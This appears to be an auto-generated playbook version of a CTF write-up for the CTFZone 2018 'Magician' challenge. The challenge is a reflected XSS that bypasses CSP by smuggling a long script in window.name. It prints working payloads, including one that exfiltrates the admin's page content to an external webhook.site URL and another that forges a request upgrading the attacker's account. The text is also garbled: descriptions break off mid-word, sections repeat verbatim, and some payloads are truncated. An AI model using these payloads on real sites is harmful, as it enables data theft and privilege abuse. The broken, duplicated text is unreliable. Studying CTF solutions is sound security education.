# Magician (web)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-30D70F7DD8653130`
> Repository: p4-team/ctf
> Original path: 2018-07-21-ctfzone-quals/web_magician/README.md
> Source: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2018-07-21-ctfzone-quals/web_magician/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** 2018 07 21 Ctfzone Quals
**Difficulty:** 

## Description

In this challenge we can see a simple website imitating a web store with stuff for magicians: The registration form contains standard login and password fields and “name” field that fill be visible in our profile: Besides editing our profile (we can change the “name” field to any string of up to 33 characters length) we can see “support” tab that suggests typical XSS task: The hardcoded URL of our profile suggests injecting into “name” field in our profile that we control - however, it’s just a bait (typical for ctf.zone) and the limit is only client-side. Removing readonly attribute from “Link to profile” field lets us redirect the operator to any website that we control. Now we gain very u

## Concept

In this challenge we can see a simple website imitating a web store with stuff for magicians: The registration form contains standard login and password fields and “name” field that fill be visible in our profile: Besides editing our profile (we can change the “name” field to any string of up to 33 characters length) we can see “support” tab that suggests typical XSS task: The hardcoded URL of our profile suggests injecting into “name” field in our profile that we control - however, it’s just a bait (typical for ctf.zone) and the limit is only client-side. Removing readonly attribute from “Link to profile” field lets us redirect the operator to any website that we control. Now we gain very u

## Objective

Reproduce the documented solution for Magician (web) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Analysis
- XSS
- XSS (command 2)
- Getting the flag

## Phases

### analysis: Analysis

In this challenge we can see a simple website imitating a web store with stuff for magicians: The registration form contains standard login and password fields and “name” field that fill be visible in our profile: Besides editing our profile (we can change the “name” field to any string of up to 33 characters length) we can see “support” tab that suggests typical XSS task: The hardcoded URL of our profile suggests injecting into “name” field in our profile that we control - however, it’s just a

Documented artifact:
Content-Security-Policy: style-src 'self' 'unsafe-inline'; script-src 'self' 'unsafe-inline' https://www.google.com/recaptcha/ https://www.gstatic.com/recaptcha/;
X-Frame-Options: ALLOW-FROM http://web-04.v7frkwrfyhsjtbpfcppnu.ctfz.one
X-XSS-Protection: 1; mode=block

### analysis: XSS

We can find a real XSS in uid parameter of profile.php script: Unfortunately, the maximum length of our payload is 36 characters. It’s too short for any meaningful action, so we need to think of something that will let us execute longer payloads. After many tires and some googling we find the solution: the name attribute of window object is not changed while redirecting to different origins. We can set it in our website and execute on vulnerable one with short payload that bypasses CSP and makes

Documented artifact:
?uuid=">

### analysis: XSS (command 2)

We can find a real XSS in uid parameter of profile.php script: Unfortunately, the maximum length of our payload is 36 characters. It’s too short for any meaningful action, so we need to think of something that will let us execute longer payloads. After many tires and some googling we find the solution: the name attribute of window object is not changed while redirecting to different origins. We can set it in our website and execute on vulnerable one with short payload that bypasses CSP and makes

Documented artifact:

window.name='alert("This is XSS!")';
window.location = 'http://web-04.v7frkwrfyhsjtbpfcppnu.ctfz.one/profile.php?uuid=%22%3E%3Ciframe%20onload=srcdoc=window.name%3E';

### flag_recovery: Getting the flag

The remaining part of the task is simple: we send the content of operator’s website to us: And observe the new option in menu: manage.php: Let’s write a payload that fills the form with our uid and gives us premium account: After refreshing our profile we can find a flag inside (unfortunately, while writing this writeup, that bot visiting website seems to be dead, so there won’t be a screenshot :( )

Documented artifact:

window.name = `

window.frameElement.onload=null;
window.location="http://webhook.site/57607bbd-c1c9-43df-87cf-1de7dfe72d01?c="+btoa(window.parent.document.body.innerHTML);
`
window.name += '’
window.location = 'http://web-04.v7frkwrfyhsjtbpfcppnu.ctfz.one/profile.php?uuid=%22%3E%3Ciframe%20onload=srcdoc=window.name%3E'

### flag_recovery: Getting the flag (command 2)

The remaining part of the task is simple: we send the content of operator’s website to us: And observe the new option in menu: manage.php: Let’s write a payload that fills the form with our uid and gives us premium account: After refreshing our profile we can find a flag inside (unfortunately, while writing this writeup, that bot visiting website seems to be dead, so there won’t be a screenshot :( )

Documented artifact:

window.name = `

window.frameElement.onload=null;
console.log(window.parent.document.body.innerHTML);
function elo()
{
document.getElementById('cudo').onload=null;
r = document.getElementById('cudo').contentWindow.document;
r.getElementsByName('user_uuid')[0].value = 'dbb306dd-28c1-4333-88ba-9588842f08e0';
r.getElementsByName('status')[0].value = 'premium';
r.getElementById('user_manage').submit();
}

`
window.name += ''
window.location = 'http://web-04.v7frkwrfyhsjtbpfcppnu.ctfz.one/profile.php?uuid=%22%3E%3Ciframe%20onload=srcdoc=window.name%3E'

### flag_recovery: Getting the flag (command 3)

The remaining part of the task is simple: we send the content of operator’s website to us: And observe the new option in menu: manage.php: Let’s write a payload that fills the form with our uid and gives us premium account: After refreshing our profile we can find a flag inside (unfortunately, while writing this writeup, that bot visiting website seems to be dead, so there won’t be a screenshot :( )

Documented artifact:
<REDACTED_FLAG>

### analysis: Rozpoznanie

W zadaniu dostajemy prostą stronę udającą sklep z artykułami dla iluzjonistów: Formularz rejestracji zawiera standardowe pole loginu i hasła oraz pole “name”, które będzie wyświetlane w profilu: Oprócz edycji profilu (możemy zmienić pole Name na dowolny napis o długości do 33 znaków) widzimy zakładkę support, która sugeruje typowe zadanie na XSS: Ustawiony na sztywno adres do naszego profilu sugeruje konieczność wstrzyknięcia naszego kodu w pole Name, które edytujemy - jest to jednak zwykła zmył

Documented artifact:
Content-Security-Policy: style-src 'self' 'unsafe-inline'; script-src 'self' 'unsafe-inline' https://www.google.com/recaptcha/ https://www.gstatic.com/recaptcha/;
X-Frame-Options: ALLOW-FROM http://web-04.v7frkwrfyhsjtbpfcppnu.ctfz.one
X-XSS-Protection: 1; mode=block

### flag_recovery: No to flaga!

Dalej już z górki: przesyłamy sobie zawartość strony, którą widzi operator: I w zwróconym kodzie zauważamy nową opcję w menu: manage.php: Napiszmy więc payload, który wypełnia formularz naszym uuid i przyznaje nam konto premium: Po czym odświeżamy nasz profil i znajdujemy w nim flagę (niestety, na moment pisanie writeupa bot odwiedzający stronę nie działa, więc nie będzie screenshota :( ):

Documented artifact:

window.name = `

window.frameElement.onload=null;
window.location="http://webhook.site/57607bbd-c1c9-43df-87cf-1de7dfe72d01?c="+btoa(window.parent.document.body.innerHTML);
`
window.name += '’
window.location = 'http://web-04.v7frkwrfyhsjtbpfcppnu.ctfz.one/profile.php?uuid=%22%3E%3Ciframe%20onload=srcdoc=window.name%3E'

### flag_recovery: No to flaga! (command 2)

Dalej już z górki: przesyłamy sobie zawartość strony, którą widzi operator: I w zwróconym kodzie zauważamy nową opcję w menu: manage.php: Napiszmy więc payload, który wypełnia formularz naszym uuid i przyznaje nam konto premium: Po czym odświeżamy nasz profil i znajdujemy w nim flagę (niestety, na moment pisanie writeupa bot odwiedzający stronę nie działa, więc nie będzie screenshota :( ):

Documented artifact:

window.name = `

window.frameElement.onload=null;
console.log(window.parent.document.body.innerHTML);
function elo()
{
document.getElementById('cudo').onload=null;
r = document.getElementById('cudo').contentWindow.document;
r.getElementsByName('user_uuid')[0].value = 'dbb306dd-28c1-4333-88ba-9588842f08e0';
r.getElementsByName('status')[0].value = 'premium';
r.getElementById('user_manage').submit();
}

`
window.name += ''
window.location = 'http://web-04.v7frkwrfyhsjtbpfcppnu.ctfz.one/profile.php?uuid=%22%3E%3Ciframe%20onload=srcdoc=window.name%3E'

### flag_recovery: No to flaga! (command 3)

Dalej już z górki: przesyłamy sobie zawartość strony, którą widzi operator: I w zwróconym kodzie zauważamy nową opcję w menu: manage.php: Napiszmy więc payload, który wypełnia formularz naszym uuid i przyznaje nam konto premium: Po czym odświeżamy nasz profil i znajdujemy w nim flagę (niestety, na moment pisanie writeupa bot odwiedzający stronę nie działa, więc nie będzie screenshota :( ):

Documented artifact:
<REDACTED_FLAG>

## Source

- Repository: `p4-team/ctf`
- Path: `2018-07-21-ctfzone-quals/web_magician/README.md`
- Commit: `d7862e2c995fb04599a71f601d3fdababf52934b`
- URL: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2018-07-21-ctfzone-quals/web_magician/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
